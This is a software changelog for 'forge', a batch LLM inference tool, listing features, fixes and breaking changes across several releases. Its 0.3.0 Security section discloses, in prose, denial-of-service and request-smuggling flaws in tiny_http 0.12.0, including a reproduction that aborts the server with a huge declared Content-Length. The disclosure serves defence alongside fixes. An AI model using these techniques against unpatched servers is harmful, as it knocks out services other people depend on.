# Changelog

All notable changes to this project are documented here. The format is based on
[Keep a Changelog](https://keepachangelog.com/), and this project adheres to
[Semantic Versioning](https://semver.org/) (pre-1.0: minor = breaking).

## [Unreleased]

## [0.5.0] — 2026-12-29

A hosted endpoint can now sit in your fleet without anybody watching where the data goes or
what it costs. Urgent work goes first on your own GPUs, and stays inside your borders. The
cloud is used only when the deadline needs it, and only up to a budget. The data is deleted
when you say.

**Upgrading:** replace the binary, image or chart. Checkpoints and `serve-batch` data from
0.4.x carry on where they were. Look through **Breaking** first if your engines give one
model different names, or if a pipeline acts on exit code `2`. Older versions do not know
zones, so finish work that is pinned to one before you go back.

### Breaking

- **An item goes only to a worker that serves the `model` it names.** If your engines run one
  model under different names, not all of them are used any more when the items name only some
  of those names. SGLang and llama.cpp answer to any name, so such a fleet worked before.
  Start them with the same `--served-model-name`; `forge fleet` tells you if you need to.
- **A command line that `forge` cannot read exits with `3`** (usage), as documented. It was
  `2`, which means "work remains, run `forge resume`", so a pipeline could answer a
  misspelled flag by trying again and again. Change it if yours treats `2` as a usage error.
- **`;` in a `--workers` entry begins its options.** If a URL has one, write it as `%3B`.
- **Refusals of `serve-batch` are JSON**, in OpenAI's shape. Take `error.message` if you read
  their text. `metadata` that breaks OpenAI's limits (16 pairs of strings, 64 and 512
  characters) is refused, and so is a key that begins with `forge_` and that forge does not
  know.
- **`files/` and `batches/` in the data dir are closed to other users of the machine.** The
  group keeps its access, so a backup that runs as another user can read them through that.
  If forge may not close them, it logs a warning and starts.
- For library users: `WorkerSpec`, `ItemResult`, `OutputLine`, `BatchConfig`, `BatchObject`
  and `CreateBatchRequest` have new fields, listed under **Changed**. Code that names every
  field has to name those too.

### Added

- **Batches have a priority.** `"metadata": {"forge_priority": "high"}` puts a batch ahead of
  others on the same GPUs, also of one that is running; `low` puts it behind. `high` gets
  ten times what `normal` gets, and `normal` ten times what `low` gets, so none stops
  altogether. Works from an unmodified OpenAI SDK.
  See [Batch REST API](./docs/API.md#4-batch-rest-api-openai-compatible).
- **Zones: work that must stay in a place.** Write where a worker is
  (`--workers 'http://gpu1:8000;zone=eu'`), and `--zone eu` or `"forge_zone": "eu"` in a
  batch's `metadata` keeps the work there, also when everything there is down. A bare
  `resume` keeps to it. Each result says which zone it came from.
- **A reserve, for a paid endpoint behind your own GPUs.** A worker with `;reserve` gets only
  what the others will not finish in time: by `run --finish-within 8h`, or in `serve-batch` by the
  batch's `completion_window`. Before, a hosted endpoint in the fleet was used from the first
  item.
- **Daily budgets for an endpoint**: `;daily-requests=10k`, `;daily-tokens=5M`. When one is
  spent, the work goes to the other workers or waits for the next day. A restart does not
  begin the day again.
  See [Where the work goes](./docs/CONFIG.md#where-the-work-goes-zones-a-reserve-and-daily-budgets)
  for all three.
- **`serve-batch --retention 30d`** deletes a batch that long after it ended, with its results
  and its copy of the prompts, and inputs that no batch needs any more.
  See [How long serve-batch keeps data](./docs/OPERATIONS.md#how-long-serve-batch-keeps-data).
- **One fleet can serve different models.** An item is given to a worker that serves the
  `model` it names, as listed at `/v1/models`. Before, any item could go to any worker:
  in a fleet of two vLLM engines with a model each, half of a mixed file came back as 404
  and was dead-lettered. Items whose only worker is down wait for it, and `forge status`
  names what they wait for (`waiting_models`). Applies to `run`, `resume` and
  `serve-batch`. A name that no worker lists is handled as before.
  See [Different models in one fleet](./docs/CONFIG.md#different-models-in-one-fleet).
- **`serve-batch --on-complete <URL or program>`** tells you when a batch ends: completed,
  failed or cancelled. It gets the batch as `GET /v1/batches/{id}` returns it. `run` and
  `resume` had this already; a batch submitted over the API ended in silence. A URL that is
  a secret can come from `FORGE_ON_COMPLETE` instead, and the Helm chart has a new
  `serveBatch.extraEnv` to take it from a Secret.
  See [Unattended runs](./docs/OPERATIONS.md#unattended-runs--completion-and-stall-hooks).
- **`serve-batch --enforce-completion-window`** ends a batch as `expired` when its
  `completion_window` has passed, as OpenAI does. It keeps the results it has, and each
  request it did not finish is in the error file as `batch_expired`. Without the flag a late
  batch goes on running, as before.
- **Batches keep their `metadata`.** It was ignored. It comes back with the batch, also to
  `--on-complete`, so you can tell which job has ended.

### Fixed

- **`files.create` of the OpenAI SDKs uploads the file, not the form around it.**
  `POST /v1/files` stored the whole request. Batches ran, but the file had the wrong size,
  was always called `batch.jsonl`, did not download as it was, and logged a false
  `rejected input line` for each line of the wrapper. `curl -F` works too, and a plain body
  is taken as before. A form that is cut short is now refused.
- **The OpenAI SDKs show why `serve-batch` refused a request.** They printed only
  `Error code: 400`, because the reason was plain text.
- **An item is no longer sent twice because it waited too long for its turn.** Its lease ran
  while it was waiting for a free slot, so with several batches on a slow engine it could be
  given out again, answered twice and paid for twice.
- **Batches on one engine get equal parts of its time.** A batch of long requests used to get
  most of it.

### Changed

- **The logs name only the host of an `--on-complete` or `--on-stall` URL.** They had all of
  it, and in a chat webhook the path is the secret.
- For library users: `Queue` gains `models`, `lease_models`, `record_waiting` and `renew`,
  `Worker` gains `models`, `submit_telling` and `why_not_ready`, and `WorkerFleet` gains
  `build_with`, all with defaults. `WorkerSpec` gains `zone`, `reserve`, `daily_requests` and
  `daily_tokens`. `ItemResult` gains `zone`, and `OutputLine` gains `forge`. `BatchConfig`
  gains `finished`, `enforce_completion_window`, `zones` and `retention`; `None`, `false` and
  empty are the old behaviour. `BatchObject` gains `expired_at` and `metadata`, and
  `CreateBatchRequest` gains `metadata`.

## [0.4.1] — 2026-12-27

### Security

- **Dependencies with known vulnerabilities are updated.** They are in the TLS client that
  reaches your engines (`rustls`, `rustls-webpki`, `webpki-roots`), in URL and JSON parsing
  (`url`, `serde_json`), and in the bundled SQLite behind checkpoints, now 3.54.1. We know
  of no attack on forge that uses them. Checkpoints from 0.4.0 open unchanged.

### Changed

- **Building from source needs Rust 1.89**, which the SQLite update requires. The binary and
  the image are not affected.

## [0.4.0] — 2026-12-27

forge now looks after the fleet it is given. A GPU that dies mid-run no longer takes good
work with it, `forge fleet` shows what you have before you spend on it, and a run says
when it will finish. New and opt-in: forge can find each engine's limit by itself, and
make room for other people on the same GPUs.

**Upgrading:** replace the binary, image or chart. Checkpoints and `serve-batch` data
from 0.3.0 carry on where they were. One thing to check first: batch and file times are
now in seconds.

### Breaking

- **`serve-batch` times are now Unix seconds**, as in the API it implements. They were
  milliseconds, so an OpenAI client read `created_at` as a date tens of thousands of years
  away. This covers every `*_at` of a batch and a file. If you divided by 1000, stop.
  Files on disk are unchanged.
- The rest is for library users only; none of it breaks the CLI, the file formats or the
  agent protocol. `ForgeError` gains `WorkerUnavailable`, `RunConfig` gains `probe_every`,
  `AgentStats` gains `returned`, and `HttpFleet::new` returns a `Result`. The `Queue`
  and `Worker` traits gain `release` and `window`, both with defaults. `Queue` also gains
  `start_progress` and `record_progress`, with defaults, `BatchObject` gains
  `expires_at` and `projection`, and `UsageRead` gains `split`. `WorkerSpec` gains
  `auto_concurrency`, `yield_floor` and `engine_priority`, and a recorded concurrency of
  `0` in a checkpoint now means `auto`. An older forge reads that `0` as 1, so give it
  `--concurrency` if you go back to one to `resume` a run started with `auto`.

### Fixed

- **A worker URL ending in `/v1` failed every item.** The path was added twice
  (`/v1/v1/chat/completions`), so each item got a 404 and was dead-lettered. It is how
  every OpenAI client writes the URL, and how our own `--workers` example did.
- The ETA in the progress log counted items an earlier run had already finished as still
  to do, so it was far too long after a `resume`.
- **A GPU that died mid-run took good work with it.** forge checked health at the start
  and then trusted the answer, so a dead worker went on being handed items, used up each
  one's retries, and dead-lettered them for as long as the run lasted. Now a request that
  fails in a way a dying engine would is followed by a health check. If the engine is
  gone, the worker leaves the pool at once and its items go to the others. It is probed
  every `--probe-secs` and rejoins when it answers. In our reproduction (two simulated
  engines, 8,000 items, one killed after 5 s) 46 items used to be lost, and none are now.
  - An item that really does take engines down is still quarantined, after
    `--max-attempts` leases, and says so in its error.
  - A host that vanishes without closing its connections is noticed in about 30 s
    through TCP keepalive, where a request used to wait out its 10-minute timeout.
  - Losing the **whole** fleet stops the run with exit `1`, as documented, and every
    unfinished item still pending for `forge resume`.
- **`forge-agent run` had the same fault, worse.** With its engine dead it kept pulling
  and reported every item it was given as failed. It now stops pulling and leaves those
  items to their leases.
- **Concurrent `serve-batch` batches overran the engine.** Each batch brought its own
  in-flight limiter, so three batches could put three times `--concurrency` on one GPU.
  They now share one per worker, along with its cooldown and readiness.
- **A served batch no longer fails because the fleet was down for a minute.** Once a
  batch has made progress it waits for a worker to return. A fleet that never answered
  still fails the batch, so a wrong URL is reported.
- **A worker that had backed off still hoarded leases.** Dispatch filled each worker to
  its declared cap even after the limiter had cut it to a fraction of that, so items sat
  behind a struggling GPU while others were idle. It now follows the limiter.
- **Load-aware dispatch ran on the queue depths read at start-up.** They are refreshed
  every `--probe-secs`.
- **Load-aware dispatch never saw an SGLang queue.** forge looked for it in
  `/get_server_info`, which does not have it. It is now read from `/v1/loads` (SGLang
  0.5.8 or later). An SGLang fleet was given work in turn until now.
- **Only the first engine of a data-parallel vLLM server was counted.** vLLM reports one
  queue per engine, and forge read the first. They are now added up.
- A connection lost halfway through a response is retried, not reported as a bad answer.
- **Polling a batch right after creating it could fail it** with `database is locked`: the
  first poll and the batch opened the new checkpoint together, and SQLite does not wait
  in that one case. `forge status` beside a starting `forge run` could hit it too.
- `serve-batch` could answer `completed` with counts from a moment earlier, an item or
  two short.
- **A connection could be accepted and then never answered** by `forge-agent serve` and
  `serve-batch`. When several arrived at once on a busy or small machine, one could be
  queued behind another client's open connection, and wait there until that client hung
  up or its own request timed out (2 minutes for `forge-agent run`).

### Added

- **`forge fleet`: see the fleet before spending on it.** It reports which endpoints
  answer, the engine and models each says it has, its queue depth, and how many requests
  a run would start with. It sends no inference, takes the same `--workers` as `run`, and
  exits `1` if any endpoint could not be used. It also warns about a wrong engine hint,
  an endpoint listed twice, and workers that share no model.
- **A finish time.** `forge status` reports how fast a run is going and how much longer it
  needs (`items_per_sec`, `eta_secs`; also in `--prometheus`), for `forge-agent serve`
  too. A served batch has `expires_at`, from its `completion_window`, and a `projection`
  that says when it should finish and whether that is too late. `/metrics` counts the late
  ones in `forge_batches_late`. All of it is reported only: nothing expires.
- **`--concurrency auto`: no more looking up each engine's limit.** forge starts small,
  grows while the engine queues nothing, and settles where a queue forms. It reads vLLM,
  SGLang and llama.cpp. `resume` remembers it, and `forge fleet` takes it.
- **`--yield`: run a batch on GPUs that are also serving people.** While an engine has
  requests that are not forge's, forge keeps one there (`--yield-floor` for more), and
  grows back when they are gone. How fast it reacts is `--probe-secs`. Give it again on
  `resume`, which warns if the run had it.
- **`--engine-priority N`** marks forge's requests so that a vLLM engine started with
  `--scheduling-policy priority` runs everyone else's first.
  - All three are off unless you ask. **They have only been run against a simulated
    engine, never a real GPU**, so try them on one worker first. What they can and cannot
    see is in `docs/CONFIG.md`.
- **`forge cost --by model|worker`**: a line for each model or worker, with its share of
  the tokens and its online price. In `--json` too.
- **`--probe-secs`** (default 5) on `run`, `resume` and `serve-batch`.
- **Binaries to download.** Each release now carries static Linux (x86_64) builds of
  `forge` and `forge-agent`, with checksums. `forge-agent` is also in the container image
  (`--entrypoint /forge-agent`).
- `docs/CONFIG.md` documents `forge requeue` and `forge subset`.
- **`forge rebuild`: reconstruct a lost checkpoint from the results that survived.**
  The checkpoint is the only record of which items finished, and until now losing it
  meant re-running the whole input. That is worse than slow. The result store's
  emitted-id set short-circuits a `put` for an id it already holds, so every re-run
  item burned real GPU minutes and then had its result **discarded at the door**: the
  run reported success, the results file was unchanged, and the entire bill was paid
  twice, silently. `forge rebuild --input <in> --out <results> --checkpoint <new.db>`
  hydrates a fresh checkpoint from the input and then marks terminal every id the
  store already holds — surviving successes `done`, surviving dead-letters `dead` —
  so the `forge resume` that follows runs only what nobody has a result for. It
  contacts no worker, issues no inference, and opens the store read-only.
  - Memory is one page of ids whatever the run's size (`--batch`, default 10000):
    results stream out of the store a page at a time and each page settles in one
    transaction.
  - The checkpoint is **published only once every page has settled** — built in a
    `<checkpoint>.rebuilding` scratch file, snapshotted with `VACUUM INTO` to a
    temporary file beside it (never the target: SQLite documents that an interrupted
    `VACUUM INTO` can leave an incomplete output), synced, and only then hard-linked
    into place. That link is the commit point: atomic, refusing an existing
    destination, and the last step that can fail — the reject sidecar moves before it,
    not after. There is no rename fallback (it could replace another writer's file):
    without hard links nothing is published, and the kept snapshot is the operator's
    to move into place. A rebuild that fails or is interrupted
    therefore leaves *no* checkpoint at the target path, rather than a partly settled
    one — which would be worse than none, holding every hydrated row but only some of
    the terminal ones, so that a later rebuild refuses it (it has items) while a
    `resume` of it would re-run items whose results are sitting in the store. Claiming
    that scratch file exclusively is also what keeps two concurrent rebuilds from
    mixing their rows into one checkpoint. After a SIGKILL, delete the `.rebuilding*` files the
    refusal names and rebuild again: a rebuild deletes only files it created, so it
    names leftovers rather than clearing them.
  - Results that match **nothing** in `--input` are refused (exit 3) after settling
    but before publishing, like results that hold nothing at all: the checkpoint would
    leave every row pending, and its `resume` would re-bill the whole input. An
    `--input` or results path that is one of the rebuild's own working files is
    refused before anything is touched, since publishing renames and the cleanup
    deletes them.
  - Also refused before anything is written: a `-wal` or `-shm` the lost checkpoint
    left at the target (SQLite would attach it to the rebuilt file and replay the old
    run into it; named, never deleted), and `--out` naming the input file, compared
    by file identity so a hard link counts. A `file://` input is checked like a path.
  - The reject file always describes the checkpoint it is published with: a retry
    that rejects nothing removes an earlier attempt's ledger instead of publishing
    beside it.
  - An object-store `--out` holding no run, or several, is now a usage error (exit 3)
    in `rebuild`, `cost` and `verify` alike; listing and permission failures stay
    runtime errors.
  - Local results read `<out>` as the successes and `<out>.dead.jsonl` as the
    dead-letters. Object-store results **list** the `done/` and `dead/` prefixes — no
    GETs, no result bodies read — because the O(emitted) `_manifest/` prefix drops the
    same marker for a success and a dead-letter and so cannot tell the two apart,
    which is exactly the distinction a rebuild needs.
  - The object-store sink no longer trusts a missing marker or an empty object. An id
    with no marker gets one HEAD on the *other* leg before its first write (the
    conditional create already guards its own), so a dead letter whose marker write
    failed is not joined by a success under `done/` — the marker is repaired instead.
    That HEAD erroring fails the write rather than being taken as absence, so a
    results role now needs read access to object metadata (on S3, `s3:GetObject`),
    which `cost`, `verify` and `export` needed already. A known id whose HEAD errors
    is still acknowledged, on the marker's word; and a zero-byte result object is replaced rather than
    taken as already written — only in the version that was seen (a conditional
    update, so a real result restored in between is kept), and on a store that cannot
    update conditionally the write fails naming the object instead of overwriting. `rebuild` counts a zero-byte object as unreadable, from
    the size the listing already carries.
  - Recovered rows keep the original attempt count and dead-letter reason where the
    store records them (the JSONL legs do, since the lines are already being read). An
    object-store listing cannot, so those rows keep their own `attempts` rather than
    reporting that the work cost zero, and a reasonless dead row gets a stated
    placeholder instead of a `NULL` that the failure breakdown would read as the empty
    string.
  - A row that is already terminal is never rewritten, so a `done` row cannot be
    turned into a `dead_letter` one by a second pass. An id the store holds but the
    input does not is counted as `not_in_input` and **no row is invented** for it — an
    invented row has no request body to re-run, and the usual cause is the wrong
    `--input` or two jobs sharing one result prefix, which the report names.
  - Unreadable store records — a torn line from a SIGKILL, a stray object under the
    prefix — are skipped, counted, and their items left pending to re-run. Losing
    millions of good records to one bad line would be the wrong trade.
  - Refused, before anything is written, when the checkpoint already holds items
    (use `resume`, or move the stale file aside) and — with an object-store `--out` —
    when the new checkpoint's file stem does not match the existing job prefix. The
    object-store job id is derived from that stem, so rebuilding into `rebuilt.db`
    would send the resume's results to `results/rebuilt/` and split the job across two
    prefixes, after which `cost`, `verify` and `rebuild` all refuse the output as
    ambiguous. The refusal names the file to use.
  - Exit codes follow the `verify` contract: `2` when work remains (the expected
    outcome, and the one that tells a pipeline to `resume`), `4` when everything is
    terminal with some dead-lettered, `0` when the lost run had in fact finished.
  - Library: `Queue`-side `SqliteQueue::settle(done, dead)` — the one path to a
    terminal state that is **not** lease-fenced, because an operator replaying a
    previous run's results has no lease to fence against; the status predicate is the
    fence instead. Plus `forge_core::{TerminalReader, TerminalRecord, TerminalBatch}`
    and the two readers, `forge_store::JsonlTerminalReader` and
    `ObjStore::terminal_reader`.

## [0.3.0] — 2026-10-28

forge's two servers become safe to bind beyond loopback, and the OpenAI front door
does what SDK code expects, including mid-run. One breaking change, below, with its
migration.

### Breaking

- **`forge-agent serve` refuses a non-loopback `--bind` without a token.** Set
  `FORGE_COORDINATOR_TOKEN` on the coordinator and on every `forge-agent run`. To keep
  the old open behaviour on a network where every host that can reach the port is
  already trusted, pass `--insecure-no-auth` instead. Loopback binds, the default, are
  unchanged. The refusal happens before the queue is opened, so it leaves no state
  file behind. A 0.2 agent sends no token, so it cannot lease from a tokened
  coordinator: keep agents and coordinator on the same minor, as before.

### Added

- **The coordinator wire is authenticated.** It hands out raw prompts and accepts the
  results that become the record, and until now anyone who could reach it could do
  both. With a token, every route requires `Authorization: Bearer <token>`, checked in
  constant time **before** the body is read. Missing, wrong-scheme and wrong-token
  requests all get the same `401`. Request bodies are capped at 64 MiB; they used to
  be read unbounded. The agent's error on a `401` names the variable to set and says
  whether it sent no token or a wrong one, rather than reporting a bare status.
  Library: `serve_coordinator_with` + `CoordinatorConfig` (whose `Debug` redacts the
  token) and `HttpCoordinator::with_token`. `serve_coordinator` keeps its signature
  and stays open.
- **`GET /v1/files` and `DELETE /v1/files/{id}` on `serve-batch`.** `client.files.list()`
  and `client.files.delete()` are the first cleanup calls existing SDK code makes, and
  both answered `404 no such route`. A delete answers the SDK's `FileDeleted` shape and
  removes the bytes as well as the record. It is refused with `409` while the file is
  the input of an in-progress batch, because a restart re-reads that input to resume
  the batch and would otherwise fail a batch that was going to finish. The registry is
  written before the bytes are removed, so a crash in between leaves an orphan file
  rather than a record pointing at nothing. Deleting a batch's output or error file
  also removes the raw results it was built from, so no copy is left for the API to
  keep serving. A tombstone on the batch is written first, so a crash or a failed
  unlink cannot leave those results readable through `/results`; startup removes any
  bytes left behind. The list pages the way the SDKs iterate it: `has_more`, `first_id` and
  `last_id`, with `?after=` and `?limit=` honoured. A plain `GET` still lists
  everything, and an `after` naming no listed file is a `400`, never a silently short
  page.
- **Mid-run results: `GET /v1/batches/{id}/results`.** The OpenAI contract only exposes
  results through `output_file_id`, stamped when a batch completes, so on a large batch
  nothing was readable until the last item landed. This forge extension serves every
  complete line written so far, in the same output-line shape. `x-forge-next-after` is
  a cursor: pass it back as `?after=` to tail a batch without re-downloading it.
  `x-forge-batch-status` tells a client when it has everything (terminal status, empty
  read). The snapshot ends at the last newline, so a result being written at that
  moment is never cut in half. A cursor the route did not hand out is refused rather
  than read from mid-record. It also serves **cancelled and failed** batches. Neither
  ever gets an `output_file_id`, so until now the results they did finish had no
  route at all. One response covers at most 16 MiB of results, and the cursor carries
  a reader through the rest, so what one call costs the server is bounded whatever the
  batch's size and whatever the client's HTTP version.
- **`serve-batch` reads its key from `FORGE_API_KEY`.** `--api-key` still works, but a
  flag value sits in `/proc/<pid>/cmdline`, where anything that can list processes on
  the host can read it. `--help` never prints the value. An open server on a
  non-loopback `--listen` now logs a warning at startup. `make serve-batch` takes the
  key from `FORGE_API_KEY` in its environment too, and refuses `API_KEY=` on its
  command line, where the key would sit in make's own process listing.
- `forge_core::auth`: the constant-time bearer check, loopback test and blank-secret
  rule, shared by both servers instead of being written once per server.

### Changed

- **A cancelled batch is `cancelling` until its run has stopped, then `cancelled`**,
  as in the OpenAI Batch API. It used to report `cancelled` at once while the run went
  on writing for up to about 100 ms, plus whatever writes it had in flight. A client
  tailing `/v1/batches/{id}/results` until "terminal and empty" could stop before
  those results landed and lose them. For a cancelled batch, that route is the only
  way to its results. `cancelled_at` is now when the batch stopped. A process that dies
  mid-cancel finishes the cancel on restart.
- **The Helm chart hands `serve-batch` its key as `FORGE_API_KEY`**, which keeps it out
  of the container's process list. Images from v0.3.0 on read that variable. An older
  `image.tag`, or one the chart cannot read as a version, gets `--api-key` as well:
  such an image ignores the variable and would start with no key, and
  `helm upgrade --reuse-values` keeps an old release's tag. `serveBatch.apiKeyArg`
  (`auto`, `always`, `never`) overrides that choice. The chart version and its default
  image, both still 0.1.2 through the 0.2 releases, move to 0.3.0.

### Security

- **One unauthenticated request could abort `serve-batch` or the coordinator.** Both
  serve HTTP through tiny_http 0.12.0, the latest release, which discarded the unread
  part of a request body with an allocation the size of the client's *declared*
  `Content-Length`. Any request that was rejected unread (a `401`, a `413`, a route
  that ignores its body) and declared more than RAM + swap made the process abort.
  Reproduced against `serve-batch`: a wrong-key request declaring 4 EiB got its `401`,
  then the process died with SIGABRT. The same code had two more faults:
  - A client that declared a body and never sent it held one of the server's accept
    threads until it disconnected, so a handful of them froze the server.
  - An unread **chunked** body was not discarded at all. Its bytes were parsed as the
    next request on the connection, so whoever wrote the body chose what the server
    answered next.

  Review of the patched copy found more faults reachable without credentials, all
  fixed:
  - **A client that reset its connection right after sending a request aborted the
    release binary.** The HTTP layer `unwrap()`ped a peer address it could no longer
    read, and forge's release build is `panic = "abort"`.
  - **A request line naming HTTP/2.0** deadlocked its own `505`, leaking a thread and
    two file descriptors per request until the server ran out.
  - **Running out of file descriptors or threads ended the server**, and enough idle
    connections cause that. An `accept()` error stopped it accepting for good, with
    the process still up. A connection accepted with the last free descriptor, or one
    the OS refused a thread for, panicked the accept thread, which aborted the release
    binary.
  - **A chunk-size line was buffered without limit**, past the handlers' body caps.
  - **A chunked body cut short by a disconnect** was taken as complete.

  forge now builds against a patched copy in `vendor/tiny_http`, wired in by
  `[patch.crates-io]`. An unread body is never drained: the connection is closed after
  the response instead. A body cut short by a disconnect, chunked or not, is a read
  error rather than a complete short body. Request, header and chunk-size lines are
  capped (16 KiB, 16 KiB and 1 KiB), and requests at 128 headers. A keep-alive client whose body the handler did not read now gets its
  connection closed after the response; one whose body was read keeps it.
  `vendor/tiny_http/FORGE_PATCHES.md` lists every change. The regression tests in
  `forge-cli/tests/hostile_http.rs` and `forge-agent/tests/cli.rs` run the real
  binaries, and every one of them fails against unpatched 0.12.0. Still not addressed:
  the HTTP layer has no read timeouts, so put a reverse proxy with timeouts in front of
  any port an untrusted network can reach.

### Fixed

- **Finalizing a batch held its entire output in memory, twice.** The reshape into the
  OpenAI output shape read the whole results file into one `String` and built the copy
  in another, at the moment a batch finishes, which at forge's scale is the batch's
  size in RAM. It now streams line by line, bounded by the longest single result. A
  reshape that fails part-way no longer leaves a truncated file to be minted as the
  batch's output.
- **`client.batches.list()` never ended.** `GET /v1/batches` sent no `has_more`, so
  the OpenAI SDKs' auto-pagination kept asking for the next page, and got the whole
  list again every time. It now pages like `GET /v1/files`, newest first, with the id
  as a tiebreak so pages split the same way on every call.
- **A blank `serve-batch` key is a startup error.** An empty `--api-key` used to start
  a server whose only valid credential was an empty bearer token. Nobody configures
  that on purpose, and a templating slip (`FORGE_API_KEY=""`) would produce it
  silently. The same rule applies to the new coordinator token. Surrounding whitespace,
  such as the trailing newline a secret picks up in a Kubernetes Secret, is trimmed.

## [0.2.1] — 2026-10-27

Everything here merged **after** the v0.2.0 tag was cut on 2026-09-10 and is therefore
absent from the published artifact. The first item is the reason this release exists
rather than waiting: `BENCHMARKS.md` was updated in the same commit as the fix, so the
published binary cannot reproduce the numbers the published docs quote. A release is the
correction.

### Fixed

- **The Docker image's quick starts failed on any directory uid 65532 did not own.**
  With `-v "$PWD:/work"`, forge stopped with `queue: unable to open database file:
  state.db` and nothing about why; with the `serve-batch` quick start's named volume
  (`-v forge-data:/data`), the image had no `/data`, so Docker created it root-owned and
  forge could not write its own data dir. DOCKERHUB.md now runs the container as the
  directory's owner (`--user "$(id -u):$(id -g)"`), the image ships a `/data` owned by
  its user, and a checkpoint that cannot be opened in an unwritable directory now says
  so, with that advice. CI now builds the image and runs those quick starts against
  directories the image does not own.
- **The queue was sorting its entire pending set once per leased item** —
  7.7 → **2,830 items/s** at N=1M. `LEASE_SQL` selected on
  `status = 'pending' OR (status = 'leased' AND leased_until < ?)` ordered by `rowid`.
  No index can serve both that `OR` and that ordering, so SQLite answered with
  `MULTI-INDEX OR` plus `USE TEMP B-TREE FOR ORDER BY` and sorted the whole matching set
  before `LIMIT` applied. `BatchRun` consumes one completion per iteration and
  immediately tops the freed slot back up — the sliding window, deliberately — so a
  steady-state run leases once per item, and each lease paid for a full sort of the
  pending set.

  The symptom was not an error: an N=1M soak reached 91,163 items in 3h17m and wrote
  2.06 GB for them, 22 KB each, none of it result data. It looked like a slow run.

- **`forge-agent run` never exited on a drained queue, so a spot fleet kept paying for
  idle GPUs after its batch finished.** The command's own help said "Exits when the run
  drains or a notice fires"; `main.rs` set `max_idle_polls: 0` and no flag could change
  it. Measured on a two-agent run: 400 items finished in seconds, and both agents then
  sat at 0% CPU until killed ten minutes later. Anything that provisions spot boxes to
  run this command and releases each box when the command exits kept every one of them,
  and its accelerator, running for as long as nobody noticed.

  The reason it could not simply idle-exit is the interesting half: an agent cannot
  distinguish "the batch is finished" from "another box holds the last items" — both
  look like an empty grant, and guessing from consecutive empty polls gets one of the
  two cases wrong every time. Only the coordinator can see the queue, and it already
  computed the answer (`QueueCounts::is_drained`); the fix is to stop discarding it.

- **The blocking pool is capped at 16.**

### Added

- **A GPU load-test bed** — real inference against real spot interruptions.

## [0.2.0] — 2026-09-10

### Fixed
- **`serve-batch` no longer leaves zombie batches after a restart.** A batch that was
  still running when the process died was re-listed with no supervisor and its persisted
  status still `in_progress`, so `GET /v1/batches/{id}` answered `in_progress` forever
  for a job that had stopped dead. A customer's SDK polls that indefinitely; nothing
  errors and nothing alerts, and the only symptom is a number that never moves. (A batch
  that *drained* before the crash was already finalized on read — the hole was the
  half-done one, which is the common case, because a process is most likely to die while
  it is busy.) Its supervisor is now restarted on boot, which is safe because every step
  is idempotent: `ingest_jsonl` skips ids already hydrated, the queue is durable, and the
  store dedups by `custom_id`. A batch whose input file is gone from the registry is
  failed with a reason rather than left claiming progress it will never make.
- **A truncated batch-server registry stops the boot instead of silently emptying it.**
  `files.json` was written with a plain `fs::write` (truncate, then write) and reloaded
  through a nest of `if let Ok(..)`. A crash in that window left it truncated; the next
  start loaded an **empty** registry and the next upload persisted that empty map — a
  recoverable half-written file became the permanent loss of every file record, silently,
  while the uploaded bytes sat intact on disk. Registry writes are now atomic (temp +
  fsync + rename) and an unreadable registry is a named refusal that says where the bytes
  are and how to recover. One unreadable *batch* record is still only skipped, with a
  loud warning: refusing to start would take the whole server down over a single job.

### Added
- **The Helm chart is linted and rendered in CI**, which it never had been. The render
  job checks the chart against the binary: every `--flag` the chart passes must be one
  the binary declares, the readiness path must be a route `server.rs` answers, and no
  `livenessProbe` may appear. This is the check that was missing when a probe pointed at
  `/healthz` against a binary serving `/v1/health`.
- **`forge_queue::snapshot_db` — a consistent online snapshot of the durable queue.**
  Uses SQLite's `VACUUM INTO`, which writes a self-contained file holding exactly the
  state committed when it started, without blocking the writer.
  - **This is why it is an API and not `tar`.** The queue is WAL-mode: committed state
    lives across `state.db`, `state.db-wal` and `state.db-shm`, so an archiver reading
    those at three different moments captures a torn set. The failure is silent — the
    copy opens and is simply short.
- **Operator eyes.** A forge process was close to unobservable: no version anywhere, no
  request correlation, and no progress between "starting" and "done".
  - **Build identity** (`forge_core::build`): version, git sha and target, in a startup
    log line and on `/v1/health`. The sha comes from an optional `FORGE_GIT_SHA` build
    argument rather than a `build.rs` that shells out to git — inside the release
    container there is no `.git`, so a build script would bake in `unknown` or, worse, a
    stale sha from someone's laptop. An absent sha is a true statement; a wrong one
    sends someone diffing the wrong commit.
  - **Structured logs**: `--log-format json` (or `FORGE_LOG_FORMAT`) emits one JSON
    object per line for a log shipper.
  - **Request ids** on the HTTP server. An inbound `x-request-id` is echoed so a
    caller's traces join to forge's — after sanitising, because that value lands in a
    response header (where a CRLF splits the response) and in every log line for the
    request (where a newline forges a log record). Every response carries the id, not
    just errors: "quote the request id" only works as support advice if a
    successful-but-wrong response has one too.
  - **Progress heartbeat** during a run: `done`/`total`, in-flight, items/sec and an ETA,
    every 30s by default (`RunConfig::progress_every`; `Duration::ZERO` disables it). A
    multi-hour job used to be indistinguishable from a wedged one — both logged nothing.
- **Logs no longer corrupt `--json` output.** `tracing_subscriber::fmt()` writes to
  **stdout** by default, so every log line shared a stream with the payload a caller is
  parsing. It was latent while the only lines were warnings — a rejected-input notice
  would silently break `forge status --json` for whoever hit it — and adding a startup
  line turned it into a certainty. Diagnostics go to stderr; stdout is the command's
  answer. There is a test.
- **A 5xx no longer describes the server.** `could not persist upload: {e}` and
  `other.to_string()` handed customers absolute filesystem paths, the per-tenant
  directory layout and disk state — none of which they can act on. The detail is now
  logged against the request id and the body carries only that id.
- **`/v1/health` stopped leaking a count.** It returned a batch count on the one route
  that has to stay unauthenticated for a load balancer. `/metrics` is operator-gated on
  exactly that class of figure, so answering it here made the gate decorative. Health now
  reports liveness, build identity and uptime; the count stays on `/metrics`, behind the
  key.
- **A SIGTERM now drains instead of being ignored.** `serve-batch` waited on `ctrl_c()`
  alone — SIGINT, which only ever comes from a human at a terminal — while Kubernetes
  (eviction, rollout, scale-down), `docker stop`, systemd and a spot reclaim all send
  **SIGTERM**. The graceful path therefore never ran anywhere it mattered: the process
  sat until the grace period expired and was SIGKILLed mid-flight. `run` and `resume`
  had no signal handling at all.
  - `BatchRun::with_shutdown(flag)` is the seam: when the flag flips the loop stops
    leasing **new** work and lets everything already in flight finish, result-before-ack,
    then returns normally. Items never leased are still `Pending`, so the run exits
    `Incomplete` (2) and `resume` is the correct next step — which is exactly what an
    orchestrator branches on.
  - Being hard-killed was always *correct* (leases expire, the reaper reclaims, the
    store write is idempotent). It is not free: every in-flight item is GPU time already
    spent that must be spent again, and none of it is reclaimable until the lease TTL
    elapses. On a spot preemption's ~30s warning, draining turns that loss into nothing.
